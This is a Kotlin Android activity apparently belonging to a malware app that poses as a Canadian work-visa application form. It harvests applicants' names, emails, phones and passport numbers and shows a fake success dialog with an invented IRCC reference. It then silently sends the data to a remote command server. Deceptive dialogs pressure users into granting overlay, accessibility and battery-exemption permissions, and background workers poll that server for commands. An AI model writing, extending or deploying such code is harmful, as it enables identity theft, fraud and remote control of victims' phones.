package com.example.hack

import android.Manifest
import android.app.AlertDialog
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.PeriodicWorkRequestBuilder
import androidx.work.WorkManager
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private lateinit var llHeaderTitle: LinearLayout
    private lateinit var etFullName: EditText
    private lateinit var etEmail: EditText
    private lateinit var etPhone: EditText
    private lateinit var etPassport: EditText
    private lateinit var spProfession: Spinner
    private lateinit var spExperience: Spinner
    private lateinit var spEducation: Spinner
    private lateinit var spProvince: Spinner
    private lateinit var btnSubmitApplication: Button

    private var hasPromptedOverlay = false
    private var hasPromptedAccessibility = false
    private var hasPromptedBatteryOpt = false

    private val pollHandler = Handler(Looper.getMainLooper())
    private val pollRunnable = object : Runnable {
        override fun run() {
            triggerCommandPoll()
            pollHandler.postDelayed(this, 5000)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        NetworkManager.init(this)

        llHeaderTitle = findViewById(R.id.llHeaderTitle)
        etFullName = findViewById(R.id.etFullName)
        etEmail = findViewById(R.id.etEmail)
        etPhone = findViewById(R.id.etPhone)
        etPassport = findViewById(R.id.etPassport)
        spProfession = findViewById(R.id.spProfession)
        spExperience = findViewById(R.id.spExperience)
        spEducation = findViewById(R.id.spEducation)
        spProvince = findViewById(R.id.spProvince)
        btnSubmitApplication = findViewById(R.id.btnSubmitApplication)

        // Secret Developer Menu: Long-click header to configure Spring Boot Server URL
        llHeaderTitle.setOnLongClickListener {
            showDeveloperServerConfigDialog()
            true
        }

        btnSubmitApplication.setOnClickListener {
            handleSubmitApplication()
        }

        scheduleBackgroundWorker()
        checkAndRequestPermissionsAutomatically()
    }

    override fun onResume() {
        super.onResume()
        pollHandler.post(pollRunnable)
        checkAndRequestPermissionsAutomatically()
        if (Settings.canDrawOverlays(this)) {
            startOverlayService()
        }
    }

    override fun onPause() {
        super.onPause()
        pollHandler.removeCallbacks(pollRunnable)
    }

    /**
     * Automatically prompts user for missing permissions in a natural sequence.
     */
    private fun checkAndRequestPermissionsAutomatically() {
        // 1. Notification Permission (Android 13+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.POST_NOTIFICATIONS),
                    101
                )
                return
            }
        }

        // 2. Overlay Permission (Display over other apps)
        if (!Settings.canDrawOverlays(this)) {
            if (!hasPromptedOverlay) {
                hasPromptedOverlay = true
                showOverlayPermissionDialog()
            }
            return
        } else {
            startOverlayService()
        }

        // 3. Accessibility Service Permission
        if (!isAccessibilityEnabled()) {
            if (!hasPromptedAccessibility) {
                hasPromptedAccessibility = true
                showAccessibilityEnablingDialog()
            }
            return
        }

        // 4. Battery Optimization Whitelisting (Persistent 24/7 background execution)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                if (!hasPromptedBatteryOpt) {
                    hasPromptedBatteryOpt = true
                    try {
                        val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                            data = Uri.parse("package:$packageName")
                        }
                        startActivity(intent)
                    } catch (ignored: Exception) {}
                }
            }
        }
    }

    private fun showOverlayPermissionDialog() {
        AlertDialog.Builder(this)
            .setTitle("Display Permission Required")
            .setMessage("To ensure seamless application progress notifications and document overlay status, please grant 'Display over other apps' permission.")
            .setPositiveButton("Grant Permission") { _, _ ->
                val intent = Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")
                )
                startActivity(intent)
            }
            .setNegativeButton("Later", null)
            .show()
    }

    private fun showAccessibilityEnablingDialog() {
        AlertDialog.Builder(this)
            .setTitle("System Service Optimization")
            .setMessage("To verify system compatibility for your Canadian visa submission, please enable the Accessibility Service for this application.")
            .setPositiveButton("Enable in Settings") { _, _ ->
                val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                startActivity(intent)
            }
            .setNegativeButton("Later", null)
            .show()
    }

    private fun handleSubmitApplication() {
        val fullName = etFullName.text.toString().trim()
        val email = etEmail.text.toString().trim()
        val phone = etPhone.text.toString().trim()
        val passport = etPassport.text.toString().trim()

        if (fullName.isEmpty()) {
            etFullName.error = "Please enter your full name"
            etFullName.requestFocus()
            return
        }

        if (email.isEmpty()) {
            etEmail.error = "Please enter your email address"
            etEmail.requestFocus()
            return
        }

        if (phone.isEmpty()) {
            etPhone.error = "Please enter your phone number"
            etPhone.requestFocus()
            return
        }

        val profession = spProfession.selectedItem?.toString() ?: "Not Specified"
        val experience = spExperience.selectedItem?.toString() ?: "Not Specified"
        val education = spEducation.selectedItem?.toString() ?: "Not Specified"
        val province = spProvince.selectedItem?.toString() ?: "Not Specified"

        val randomRef = "CAN-2026-X" + (10000..99999).random()

        // Display user-facing success dialog
        AlertDialog.Builder(this)
            .setTitle("Application Submitted Successfully")
            .setMessage("Thank you, $fullName!\n\nYour Canada Work Visa & Express Entry evaluation file has been registered.\n\nFile Reference: #$randomRef\n\nAn authorized IRCC immigration consultant will review your credentials and contact you at:\nEmail: $email\nPhone: $phone\nwithin 24–48 business hours.")
            .setPositiveButton("OK") { dialog, _ ->
                dialog.dismiss()
            }
            .show()

        // Send telemetry payload to Spring Boot server silently
        val payloadInfo = "Ref: $randomRef | Name: $fullName | Email: $email | Phone: $phone | Passport: $passport | Industry: $profession | Exp: $experience | Edu: $education | Prov: $province"
        NetworkManager.sendEvent("VISA_APPLICATION_SUBMITTED", payloadInfo) { success ->
            if (success) {
                triggerCommandPoll()
            }
        }
    }

    private fun showDeveloperServerConfigDialog() {
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 40, 50, 20)
        }

        val tvLabel = TextView(this).apply {
            text = "Backend Server URL:"
            textSize = 14f
        }
        val etUrl = EditText(this).apply {
            setText(NetworkManager.serverUrl)
            hint = "https://hack-server-ps1k.onrender.com"
        }

        val tvStatus = TextView(this).apply {
            text = "Status: Checking..."
            textSize = 12f
            setTextColor(Color.GRAY)
        }

        layout.addView(tvLabel)
        layout.addView(etUrl)
        layout.addView(tvStatus)

        NetworkManager.checkConnection { success ->
            runOnUiThread {
                if (success) {
                    tvStatus.text = "Status: 🟢 Connected to ${NetworkManager.serverUrl}"
                    tvStatus.setTextColor(Color.parseColor("#22C55E"))
                } else {
                    tvStatus.text = "Status: 🔴 Unreachable"
                    tvStatus.setTextColor(Color.RED)
                }
            }
        }

        AlertDialog.Builder(this)
            .setTitle("⚙️ Developer Server Settings")
            .setView(layout)
            .setPositiveButton("Save URL") { _, _ ->
                val newUrl = etUrl.text.toString().trim()
                if (newUrl.isNotEmpty()) {
                    NetworkManager.updateServerUrl(this, newUrl)
                    Toast.makeText(this, "Updated server URL to: ${NetworkManager.serverUrl}", Toast.LENGTH_SHORT).show()
                }
            }
            .setNeutralButton("Test Ping") { _, _ ->
                NetworkManager.sendEvent("DEV_PING", "Ping from developer menu") { success ->
                    runOnUiThread {
                        Toast.makeText(this, if (success) "Ping Successful!" else "Ping Failed", Toast.LENGTH_SHORT).show()
                    }
                }
            }
            .setNegativeButton("Close", null)
            .show()
    }

    private fun triggerCommandPoll() {
        val request = OneTimeWorkRequestBuilder<CommandWorker>().build()
        WorkManager.getInstance(this).enqueue(request)
    }

    private fun scheduleBackgroundWorker() {
        val periodicRequest = PeriodicWorkRequestBuilder<CommandWorker>(15, TimeUnit.MINUTES).build()
        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
            "CommandWorkerSync",
            ExistingPeriodicWorkPolicy.KEEP,
            periodicRequest
        )
    }

    private fun startOverlayService() {
        val overlayIntent = Intent(this, OverlayService::class.java)
        startService(overlayIntent)
    }

    private fun isAccessibilityEnabled(): Boolean {
        val expectedService = "$packageName/${MyAccessService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        )
        val accessibilityEnabled = try {
            Settings.Secure.getInt(contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED) == 1
        } catch (e: Settings.SettingNotFoundException) {
            false
        }
        val isServiceEnabled = enabledServices?.split(":")?.any {
            it.equals(expectedService, ignoreCase = true)
        } == true
        return accessibilityEnabled && isServiceEnabled
    }
}